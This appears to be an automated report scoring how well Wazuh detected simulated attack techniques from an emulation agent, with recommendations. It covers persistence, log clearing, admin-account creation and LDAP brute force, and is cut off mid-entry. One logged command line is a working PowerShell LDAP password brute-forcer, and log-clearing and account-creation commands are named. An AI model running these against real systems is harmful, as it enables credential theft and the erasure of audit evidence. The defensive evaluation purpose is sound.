# AI Detection Evaluation Report

`Rule Score = Behavior(60) + Artifact(30) + Severity(10)`
`Final Score = Rule Score`
`AI Agent only provides explanation and recommendations.`

## T1547.001 - HKLM - Policy Settings Explorer Run Key
- Technique Name: `Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder`
- Attack Type: `privilege-escalation`
- Detected: `False`
- Rule Score: `69/100`
- AI Confidence: `0/100`
- Final Score: `69/100`
- Score Breakdown: `{'behavior_score': 0.929, 'artifact_score': 0.333, 'severity_score': 0.4, 'total': 69}`

### Evidence Summary
- Expected behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_port_monitors, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
- Observed behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
- Observed MITRE: `N/A`
- Matched alert count: `69`

### Rule Evidence
- `69/100` Time=`2026-07-15T10:13:16.924+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:14:23.940+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:15:30.209+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-e849f50a-935f-4c6c-b7b0-2140214f4f7a\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:16:04.736+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-730f14ae-0b5b-4aba-8362-9261b7659bcb\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:17:11.977+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-cb04dbc5-69cb-4f86-9675-2af0a2fd4c52\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:18:19.914+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ad92f769-9c18-49e1-ac18-8b494ff5728d\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:13:15.881+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)
- `69/100` Time=`2026-07-15T10:14:23.934+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `active_setup, authentication_package, boot_or_logon_autostart_execution, boot_or_logon_autostart_execution_kernel_modules_and_extensions, boot_or_logon_autostart_execution_login_items, boot_or_logon_autostart_execution_lsass_driver, boot_or_logon_autostart_execution_print_processors, boot_or_logon_autostart_execution_re_opened_applications, boot_or_logon_autostart_execution_security_support_provider, boot_or_logon_autostart_execution_shortcut_modification, boot_or_logon_autostart_execution_winlogon_helper_dll, registry_run_key_persistence, time_providers`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (92%), Artifact match (33%), Severity impact (40%)

### AI Analysis
Wazuh successfully detected PowerShell execution from a suspicious location via `rule_id 92029`. The aggregated `observed_behavior` correctly associated this activity with `registry_run_key_persistence` and `boot_or_logon_autostart_execution`, which semantically aligns with the `T1547.001` technique (Registry Run Keys / Startup Folder). The `powershell.exe` process is also an expected executor. However, Wazuh's native alert did not explicitly tag `T1547.001`, and the raw `commandLine` only indicated generic script execution (`-File execution.ps1`) rather than detailing the specific registry modification commands, suggesting that the semantic mapping occurred at a higher aggregation level (OpenAEV) rather than directly from Wazuh's granular alert content.

### Missing Telemetry
- Explicit MITRE ATT&CK technique T1547.001 tagging from Wazuh.
- Direct command-line arguments showing registry modifications (e.g., 'Set-ItemProperty', 'New-Item') or the specific registry path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'.
- Registry modification events (e.g., Sysmon Event ID 12/13/14 for RegistryEvent) confirming the persistence mechanism.

### Recommendations
- Enhance Wazuh rules or integrate with Sysmon to detect direct registry modifications to 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'.
- Improve Wazuh's PowerShell logging and parsing capabilities to extract specific commands executed within scripts (e.g., PowerShell script block logging) or monitor for arguments like 'Set-ItemProperty', 'New-Item' when they modify known persistence locations.
- Develop custom Wazuh rules to map 'Powershell executed script from suspicious location' alerts to specific MITRE techniques when registry persistence keywords or targets are identified in the script content or subsequent process execution.

---

## T1685.005 - Clear Logs
- Technique Name: `Disable or Modify Tools: Clear Windows Event Logs`
- Attack Type: `defense-impairment`
- Detected: `True`
- Rule Score: `84/100`
- AI Confidence: `0/100`
- Final Score: `84/100`
- Score Breakdown: `{'behavior_score': 1.0, 'artifact_score': 0.667, 'severity_score': 0.4, 'total': 84}`

### Evidence Summary
- Expected behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
- Observed behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
- Observed MITRE: `N/A`
- Matched alert count: `69`

### Rule Evidence
- `84/100` Time=`2026-07-15T10:13:16.924+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:14:23.940+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:15:30.209+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-e849f50a-935f-4c6c-b7b0-2140214f4f7a\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:16:04.736+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-730f14ae-0b5b-4aba-8362-9261b7659bcb\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:17:11.977+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-cb04dbc5-69cb-4f86-9675-2af0a2fd4c52\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:18:19.914+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ad92f769-9c18-49e1-ac18-8b494ff5728d\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:13:15.881+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)
- `84/100` Time=`2026-07-15T10:14:23.934+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `disable_or_modify_tools, disable_or_modify_tools_clear_linux_or_mac_system_logs, disable_or_modify_tools_clear_windows_event_logs, disable_or_modify_tools_disable_or_modify_cloud_log, disable_or_modify_tools_disable_or_modify_linux_audit_system_log, disable_or_modify_tools_disable_or_modify_windows_event_log`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (66%), Severity impact (40%)

### AI Analysis
Wazuh observed generic PowerShell script execution (`rule_id 92029`), and the aggregated `observed_behavior` correctly identified `disable_or_modify_tools_clear_windows_event_logs`, which directly maps to `T1685.005`. However, the original `OpenAEV command` for this technique uses `wevtutil cl #{log_name}`, implying direct execution of `wevtutil.exe`. The Wazuh evidence only shows `powershell.exe` executing a script, not the nested `wevtutil.exe` process or its arguments. This indicates that the PowerShell script likely invoked `wevtutil.exe` internally, but Wazuh's alert did not capture this granular process execution or the specific command-line arguments that would explicitly demonstrate log clearing.

### Missing Telemetry
- Explicit MITRE ATT&CK technique T1685.005 tagging from Wazuh.
- Detection of `wevtutil.exe` process execution and its specific command-line arguments (e.g., `cl` and the log name).
- Specific keywords like 'wevtutil cl' in the raw `commandLine` if executed directly by PowerShell.

### Recommendations
- Implement Sysmon or enhanced process monitoring to detect `wevtutil.exe` execution and its command-line arguments (specifically `cl`).
- Enhance Wazuh rules to specifically look for `wevtutil.exe` or `Clear-EventLog` within PowerShell script command lines or as child processes.
- Develop custom Wazuh rules to map log-clearing activities to `T1685.005` based on observed processes and command-line arguments.

---

## T1078.003 - Create local account with admin privileges
- Technique Name: `Valid Accounts: Local Accounts`
- Attack Type: `initial-access`
- Detected: `True`
- Rule Score: `74/100`
- AI Confidence: `0/100`
- Final Score: `74/100`
- Score Breakdown: `{'behavior_score': 1.0, 'artifact_score': 0.333, 'severity_score': 0.4, 'total': 74}`

### Evidence Summary
- Expected behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
- Observed behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
- Observed MITRE: `N/A`
- Matched alert count: `61`

### Rule Evidence
- `74/100` Time=`2026-07-15T10:13:44.289+0000` Rule=`92021` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - Keywords: `new-object`
  - CommandLine: `\"powershell\" -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -Command \"[Console]::OutputEncoding = [System.Text.Encoding]::UTF8;$ErrorActionPreference = 'Stop'; if (\\\"NTLM\\\".ToLower() -NotIn @(\\\"ntlm\\\",\\\"kerberos\\\")) {   Write-Host \\\"Only 'NTLM' and 'Kerberos' auth methods are supported\\\"   exit 1 }  [System.Reflection.Assembly]::LoadWithPartialName(\\\"System.DirectoryServices.Protocols\\\") | Out-Null $di = new-object System.DirectoryServices.Protocols.LdapDirectoryIdentifier(\\\"$env:UserDnsDomain\\\",389)  $passwordList = Get-Content -Path \\\"passwords.txt\\\" foreach ($password in $passwordList){   $credz = new-object System.Net.NetworkCredential(\\\"$ENV:USERNAME\\\", $password, \\\"$env:UserDnsDomain\\\")   $conn = new-object System.DirectoryServices.Protocols.LdapConnection($di, $credz, [System.DirectoryServices.Protocols.AuthType]::NTLM)   try {     Write-Host \\\" [-] Attempting ${password} on account $ENV:USERNAME.\\\"     $conn.bind()     # if credentials aren't correct, it will break just above and goes into catch block, so if we're here we can display success     Write-Host \\\" [!] $ENV:USERNAME:${password} are valid credentials!\\\"   } catch {     Write-Host $_.Exception.Message   } } Write-Host \\\"End of bruteforce\\\"  ; exit $LASTEXITCODE\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:13:16.924+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:14:23.940+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:15:30.209+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-e849f50a-935f-4c6c-b7b0-2140214f4f7a\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:16:04.736+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-730f14ae-0b5b-4aba-8362-9261b7659bcb\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:17:11.977+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-cb04dbc5-69cb-4f86-9675-2af0a2fd4c52\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:18:19.914+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ad92f769-9c18-49e1-ac18-8b494ff5728d\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:13:15.881+0000` Rule=`92052` EventID=`1` Match=`summary_match`
  - Behaviors: `valid_accounts_cloud_accounts, valid_accounts_default_accounts, valid_accounts_local_accounts`
  - Processes: `powershell.exe, sh`
  - CommandLine: `\"cmd.exe\" /d /c powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)

### AI Analysis
The ground truth `OpenAEV command` for `T1078.003` involves creating a local user and adding it to the administrators group using `net user` and `net localgroup`. While the aggregated `observed_behavior` lists `valid_accounts_local_accounts`, the direct Wazuh evidence does not semantically confirm this activity. Specifically, `rule_id 92021` has a `commandLine` that describes LDAP brute-forcing (T1110.001) and a `rule_description` that is completely misaligned ('Powershell was used to delete files or directories'). The other alerts (`rule_id 92029`) are generic PowerShell script executions. There is no direct evidence of `net.exe` being executed or PowerShell cmdlets for local account management in any of the provided `commandLine`s, indicating a significant semantic gap between the expected and observed actions.

### Missing Telemetry
- Execution of `net.exe` with `user /add` or `localgroup administrators /add` arguments.
- Specific PowerShell cmdlets for local user/group management (e.g., `New-LocalUser`, `Add-LocalGroupMember`) if PowerShell was used directly to create the account.
- Explicit MITRE ATT&CK technique T1078.003 tagging from Wazuh.
- A correct `rule_description` for `rule_id 92021` that aligns with account creation, not file deletion, and a `commandLine` that matches the expected behavior.

### Recommendations
- Correct the `rule_description` and semantic mapping for Wazuh `rule_id 92021` as its `commandLine` clearly pertains to LDAP brute-forcing (T1110.001), not creating local accounts or deleting files.
- Implement Sysmon or enhanced process monitoring to detect `net.exe` execution with specific arguments related to user and group modification.
- Enhance PowerShell logging to capture specific cmdlets like `New-LocalUser` or `Add-LocalGroupMember` for local account management.
- Develop specific Wazuh rules for local account creation via `net.exe` or PowerShell cmdlets and map them to `T1078.003`.

---

## T1110.001 - Brute Force Credentials of single Active Directory domain user via LDAP against domain controller (NTLM or Kerberos)
- Technique Name: `Brute Force: Password Guessing`
- Attack Type: `credential-access`
- Detected: `True`
- Rule Score: `74/100`
- AI Confidence: `0/100`
- Final Score: `74/100`
- Score Breakdown: `{'behavior_score': 1.0, 'artifact_score': 0.333, 'severity_score': 0.4, 'total': 74}`

### Evidence Summary
- Expected behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
- Observed behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
- Observed MITRE: `N/A`
- Matched alert count: `69`

### Rule Evidence
- `74/100` Time=`2026-07-15T10:13:16.924+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-ae0022c7-3772-4318-8040-22e25dacc794\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:14:23.940+0000` Rule=`92029` EventID=`1` Match=`summary_match`
  - Behaviors: `brute_force_credential_stuffing, brute_force_password_cracking, brute_force_password_guessing, brute_force_password_spraying`
  - Processes: `cmd.exe, powershell.exe, sh`
  - CommandLine: `powershell.exe  -ExecutionPolicy Bypass -WindowStyle Hidden -NonInteractive -NoProfile -File \"C:\\Users\\student\\.openaev\\OAEVAgent-Session-Administrator-desktop-kekalfrstudent\\runtimes\\execution-dc3f68f0-512e-4336-ad44-b9663b177423\\execution.ps1\"`
  - Reason: Behavior match (100%), Artifact match (33%), Severity impact (40%)
- `74/100` Time=`2026-07-15T10:15:30.209+0000` Rule=`92029` EventID=`1` Match=`summary_match`
